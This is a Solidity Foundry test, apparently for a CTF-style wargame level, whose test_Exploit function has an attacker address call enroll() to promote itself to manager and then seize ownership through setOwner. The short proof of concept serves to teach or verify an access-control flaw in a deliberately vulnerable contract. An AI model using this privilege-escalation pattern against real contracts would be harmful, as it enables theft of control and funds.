// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Registry.sol";

contract RegistryTest is Test {
    Registry level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Registry();
    }

    function test_Exploit() public {
        vm.startPrank(attacker);
        level.enroll(); // auto-ascenso a manager
        level.setOwner(attacker);
        vm.stopPrank();
        assertEq(level.owner(), attacker, "no somos owner");
    }
}
